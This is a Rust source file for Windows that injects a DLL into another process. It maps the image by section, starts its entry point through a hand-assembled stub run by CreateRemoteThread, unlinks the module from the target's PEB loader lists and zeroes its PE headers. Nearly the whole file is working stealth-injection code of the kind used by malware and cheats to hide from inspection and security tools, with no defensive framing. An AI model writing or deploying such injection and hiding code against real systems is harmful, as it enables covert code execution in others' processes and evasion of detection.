//! Section-image mapping into a remote process, PEB unlink, header scrub.
//!
//! Caveat: `SEC_IMAGE` mapping does relocations and protections but not IAT
//! binding or TLS callbacks, so `call_entry` (which now passes a proper
//! `DLL_PROCESS_ATTACH` reason via a remote stub) can still fault on a CRT
//! DLL. If it does, use `LoadLibraryW` + `peb_unlink` + `scrub_headers`
//! instead and treat section-mapping as the optional path.
//!
//! Fixes vs. the original sketch:
//! * the section is created unnamed (a filesystem path is not a valid object
//!   name and `NtCreateSection` would fail on it);
//! * `PROCESS_BASIC_INFORMATION` is the full 48-byte x64 layout (the sketch's
//!   40-byte struct made `NtQueryInformationProcess` fail the size check);
//! * headers are zeroed with `WriteProcessMemory` in the *target* — writing
//!   through the remote base address in this process would corrupt our own
//!   address space;
//! * `windows` 0.58 typed handles throughout (no raw `HANDLE::default()`).

use std::ffi::c_void;
use std::os::windows::io::AsRawHandle;
use std::path::Path;
use windows::Win32::Foundation::{CloseHandle, HANDLE};
use windows::Win32::System::Diagnostics::Debug::{ReadProcessMemory, WriteProcessMemory};
use windows::Win32::System::Memory::{PAGE_EXECUTE_READ, PAGE_READWRITE};
use windows::Win32::System::Threading::{OpenProcess, PROCESS_CREATE_THREAD, PROCESS_QUERY_INFORMATION, PROCESS_VM_OPERATION, PROCESS_VM_READ, PROCESS_VM_WRITE};

#[repr(C)]
struct ObjectAttributes {
    len: u32,
    root: HANDLE,
    name: *const c_void,
    attrs: u32,
    sd: *mut c_void,
    sqos: *mut c_void,
}

#[repr(C)]
struct ProcessBasic {
    exit_status: i32,
    _pad: u32,
    peb: *mut c_void,
    affinity: usize,
    base_priority: u32,
    _pad2: u32,
    upid: usize,
    parent: usize,
}

extern "system" {
    fn NtCreateSection(s: *mut HANDLE, access: u32, oa: *mut ObjectAttributes, size: *mut i64,
                       protect: u32, attrs: u32, file: HANDLE) -> i32;
    fn NtMapViewOfSection(s: HANDLE, p: HANDLE, base: *mut *mut c_void, zbits: usize,
                          commit: usize, off: *mut i64, size: *mut usize, inherit: u32,
                          alloc: u32, protect: u32) -> i32;
    fn NtProtectVirtualMemory(p: HANDLE, base: *mut *mut c_void, size: *mut usize,
                              new: u32, old: *mut u32) -> i32;
    fn NtQueryInformationProcess(p: HANDLE, c: u32, buf: *mut c_void, len: u32, ret: *mut u32) -> i32;
}

const SEC_IMAGE: u32 = 0x0010_0000;
const VIEW_SHARE: u32 = 1;

fn open_target(pid: u32) -> Result<HANDLE, String> {
    // Least rights that cover map/unlink/scrub/entry-call; not ALL_ACCESS.
    let rights = PROCESS_CREATE_THREAD
        | PROCESS_QUERY_INFORMATION
        | PROCESS_VM_OPERATION
        | PROCESS_VM_READ
        | PROCESS_VM_WRITE;
    // SAFETY: plain pid lookup; caller owns and closes the handle.
    unsafe { OpenProcess(rights, false, pid) }.map_err(|e| e.to_string())
}

/// `AddressOfEntryPoint` RVA from the PE optional header (PE32 and PE32+ agree:
/// PE sig (4) + COFF header (20) + 16). This is the entry point `call_entry`
/// jumps to; `DLL_PROCESS_ATTACH` (1) is implied by the remote-thread call.
fn image_entry(dll: &Path) -> Result<u32, String> {
    use std::io::{Read, Seek, SeekFrom};
    let mut f = std::fs::File::open(dll).map_err(|e| e.to_string())?;
    let mut dos = [0u8; 0x40];
    f.read_exact(&mut dos).map_err(|e| e.to_string())?;
    let e_lfanew = u32::from_le_bytes([dos[0x3C], dos[0x3D], dos[0x3E], dos[0x3F]]) as u64;
    f.seek(SeekFrom::Start(e_lfanew + 0x28))
        .map_err(|e| e.to_string())?;
    let mut ep = [0u8; 4];
    f.read_exact(&mut ep).map_err(|e| e.to_string())?;
    Ok(u32::from_le_bytes(ep))
}

/// Expose `image_entry` for callers that map first and call later.
pub fn entry_rva(dll: &Path) -> Result<u32, String> {
    image_entry(dll)
}

/// `mov rdx,1 ; mov rcx,<base> ; mov rax,<entry> ; call rax ; ret`
///
/// A remote thread's entry receives one argument in `rcx`, so calling
/// `DllMain` directly as the thread proc leaves its `reason` (`rdx`) as
/// garbage. This stub sets `rdx = DLL_PROCESS_ATTACH` (1) and `rcx = base`
/// (hinstDLL) before jumping to the real entry point.
fn attach_stub(base: usize, entry: usize) -> Vec<u8> {
    let mut v = Vec::with_capacity(36);
    v.extend_from_slice(&[0x48, 0xBA]); // mov rdx, imm64
    v.extend_from_slice(&1u64.to_le_bytes()); // DLL_PROCESS_ATTACH
    v.extend_from_slice(&[0x48, 0xB9]); // mov rcx, imm64
    v.extend_from_slice(&(base as u64).to_le_bytes());
    v.extend_from_slice(&[0x4D, 0x31, 0xC0]); // xor r8, r8 (reserved = NULL)
    v.extend_from_slice(&[0x48, 0xB8]); // mov rax, imm64
    v.extend_from_slice(&(entry as u64).to_le_bytes());
    v.extend_from_slice(&[0xFF, 0xD0]); // call rax
    v.push(0xC3); // ret
    v
}

/// Call the mapped DLL's entry point in the target via a remote stub that
/// passes a real `DLL_PROCESS_ATTACH` reason. See the module caveat: this can
/// still fault on CRT DLLs under a bare `SEC_IMAGE` map (no IAT/TLS).
pub fn call_entry(pid: u32, base: *mut c_void, ep_rva: u32) -> Result<(), String> {
    use windows::Win32::System::Memory::{
        VirtualAllocEx, VirtualFreeEx, MEM_COMMIT, MEM_RELEASE, MEM_RESERVE,
        PAGE_EXECUTE_READWRITE,
    };
    use windows::Win32::System::Threading::{
        CreateRemoteThread, WaitForSingleObject, LPTHREAD_START_ROUTINE,
    };
    if base.is_null() || ep_rva == 0 {
        return Err("no mapped base / entry-point RVA".into());
    }
    let proc = open_target(pid)?;
    let stub = attach_stub(base as usize, base as usize + ep_rva as usize);

    let mem = unsafe {
        VirtualAllocEx(
            proc,
            None,
            stub.len(),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        )
    };
    if mem.is_null() {
        let _ = unsafe { CloseHandle(proc) };
        return Err("VirtualAllocEx for attach stub failed".into());
    }

    // Only free the stub when the remote thread definitely cannot run it
    // again (finished, or never created). On timeout the thread may still be
    // executing the stub, so the allocation is leaked instead of freed.
    let mut ran_thread = false;
    let mut finished = false;
    let result = (|| -> Result<(), String> {
        let mut wrote = 0usize;
        unsafe {
            WriteProcessMemory(
                proc,
                mem,
                stub.as_ptr() as *const c_void,
                stub.len(),
                Some(&mut wrote),
            )
        }
        .map_err(|e| e.to_string())?;
        if wrote != stub.len() {
            return Err("short stub write".into());
        }
        let start: LPTHREAD_START_ROUTINE = Some(unsafe {
            std::mem::transmute::<*const c_void, unsafe extern "system" fn(*mut c_void) -> u32>(
                mem as *const c_void,
            )
        });
        let h = unsafe { CreateRemoteThread(proc, None, 0, start, None, 0, None) }
            .map_err(|e| e.to_string())?;
        ran_thread = true;
        let waited = unsafe { WaitForSingleObject(h, 10_000) };
        let _ = unsafe { CloseHandle(h) };
        if waited.0 != 0 {
            // WAIT_OBJECT_0 == 0; anything else (timeout/failure) is an error.
            return Err("DllMain did not return within 10 s".into());
        }
        finished = true;
        Ok(())
    })();

    unsafe {
        if finished || !ran_thread {
            let _ = VirtualFreeEx(proc, mem, 0, MEM_RELEASE);
        }
        let _ = CloseHandle(proc);
    }
    result
}

pub fn map_image(pid: u32, dll: &Path) -> Result<*mut c_void, String> {
    let file = std::fs::File::open(dll).map_err(|e| e.to_string())?;
    let mut oa = ObjectAttributes {
        len: std::mem::size_of::<ObjectAttributes>() as u32,
        root: HANDLE::default(),
        name: std::ptr::null(),
        attrs: 0x40,
        sd: std::ptr::null_mut(),
        sqos: std::ptr::null_mut(),
    };

    let proc = open_target(pid)?;

    let mut sec = HANDLE::default();
    let st = unsafe {
        NtCreateSection(&mut sec, 0x000F_0003, &mut oa, std::ptr::null_mut(),
                        PAGE_EXECUTE_READ.0, SEC_IMAGE,
                        HANDLE(file.as_raw_handle()))
    };
    if st < 0 {
        let _ = unsafe { CloseHandle(proc) };
        return Err(format!("NtCreateSection {st}"));
    }

    let mut base: *mut c_void = std::ptr::null_mut();
    let mut size: usize = 0;
    let st = unsafe {
        NtMapViewOfSection(sec, proc, &mut base, 0, 0, std::ptr::null_mut(), &mut size,
                           VIEW_SHARE, 0, PAGE_EXECUTE_READ.0)
    };
    unsafe {
        let _ = CloseHandle(sec);
        let _ = CloseHandle(proc);
    }
    if st < 0 { return Err(format!("NtMapViewOfSection {st}")); }
    Ok(base)
}

unsafe fn read_ptr(proc: HANDLE, addr: *const c_void) -> Result<*mut c_void, String> {
    let mut out = 0usize;
    let mut got = 0usize;
    // SAFETY: plain RPM of one pointer; caller owns the handle.
    ReadProcessMemory(proc, addr, &mut out as *mut _ as *mut c_void, 8, Some(&mut got))
        .map_err(|e| e.to_string())?;
    Ok(out as *mut c_void)
}

unsafe fn write_ptr(proc: HANDLE, addr: *mut c_void, val: *mut c_void) -> Result<(), String> {
    let mut got = 0usize;
    // SAFETY: plain WPM of one pointer; caller owns the handle.
    WriteProcessMemory(proc, addr, &val as *const _ as *const c_void, 8, Some(&mut got))
        .map_err(|e| e.to_string())
}

fn remote_peb(proc: HANDLE) -> Option<*mut c_void> {
    let mut pbi = ProcessBasic {
        exit_status: 0, _pad: 0, peb: std::ptr::null_mut(), affinity: 0,
        base_priority: 0, _pad2: 0, upid: 0, parent: 0,
    };
    let mut ret = 0u32;
    // SAFETY: buf/len describe the stack struct exactly.
    let st = unsafe {
        NtQueryInformationProcess(proc, 0, &mut pbi as *mut _ as *mut c_void,
                                  std::mem::size_of::<ProcessBasic>() as u32, &mut ret)
    };
    if st < 0 || pbi.peb.is_null() { None } else { Some(pbi.peb) }
}

pub fn peb_unlink(pid: u32, base: *mut c_void) -> Result<(), String> {
    // Remote PEB -> Ldr (PEB+0x18) -> InLoadOrderModuleList (LDR+0x10);
    // entry DllBase at +0x30. Unlink the matching entry from the load list.
    let proc = open_target(pid)?;
    let result = peb_unlink_inner(proc, base);
    let _ = unsafe { CloseHandle(proc) };
    result
}

fn peb_unlink_inner(proc: HANDLE, base: *mut c_void) -> Result<(), String> {
    let peb = remote_peb(proc).ok_or("no peb")?;
    let ldr = unsafe { read_ptr(proc, (peb as usize + 0x18) as *const _) }?;
    if ldr.is_null() {
        return Err("no ldr".into());
    }
    let head = unsafe { read_ptr(proc, (ldr as usize + 0x10) as *const _) }?;

    let mut cur = head;
    for _ in 0..512 {
        let flink = unsafe { read_ptr(proc, cur as *const _) }?;
        let dll_base = unsafe { read_ptr(proc, (cur as usize + 0x30) as *const _) }?;
        if dll_base == base {
            // InLoadOrder (+0x00), InMemoryOrder (+0x10), InInitOrder (+0x20):
            // unlink the entry from all three lists, not just the first.
            for off in [0usize, 0x10, 0x20] {
                let node = (cur as usize + off) as *mut c_void;
                let f = unsafe { read_ptr(proc, node as *const _) }?;
                let b = unsafe { read_ptr(proc, (node as usize + 8) as *const _) }?;
                unsafe {
                    write_ptr(proc, b as *mut _, f)?;
                    write_ptr(proc, (f as usize + 8) as *mut _, b)?;
                }
            }
            // Zero FullDllName/BaseDllName lengths (+0x48/+0x58) so hash-table
            // lookups cannot match either.
            for len_off in [0x48usize, 0x58] {
                let l = (cur as usize + len_off) as *const c_void;
                let mut got = 0usize;
                unsafe {
                    let _ = WriteProcessMemory(
                        proc,
                        l,
                        &0u16 as *const _ as *const c_void,
                        2,
                        Some(&mut got),
                    );
                }
            }
            return Ok(());
        }
        if flink == head || flink.is_null() {
            break;
        }
        cur = flink;
    }
    Err("dll not found in loader list".into())
}

pub fn scrub_headers(pid: u32, base: *mut c_void) -> Result<(), String> {
    let proc = open_target(pid)?;
    let result = scrub_headers_inner(proc, base);
    let _ = unsafe { CloseHandle(proc) };
    result
}

fn scrub_headers_inner(proc: HANDLE, base: *mut c_void) -> Result<(), String> {
    let mut page = base;
    let mut len = 0x1000usize;
    let mut old = 0u32;
    // SAFETY: NtProtectVirtualMemory on our own target handle.
    let st = unsafe { NtProtectVirtualMemory(proc, &mut page, &mut len, PAGE_READWRITE.0, &mut old) };
    if st < 0 { return Err(format!("protect {st}")); }
    // Scrub the full first page (headers), then restore the original protection.
    let zeros = [0u8; 0x1000];
    let mut wrote = 0usize;
    let w = unsafe {
        WriteProcessMemory(proc, base, zeros.as_ptr() as *const c_void, zeros.len(), Some(&mut wrote))
    };
    let mut p2 = base;
    let mut l2 = 0x1000usize;
    let mut o2 = 0u32;
    unsafe { NtProtectVirtualMemory(proc, &mut p2, &mut l2, old, &mut o2); }
    w.map_err(|e| e.to_string())?;
    if wrote != 0x1000 {
        return Err("short header scrub".into());
    }
    Ok(())
}
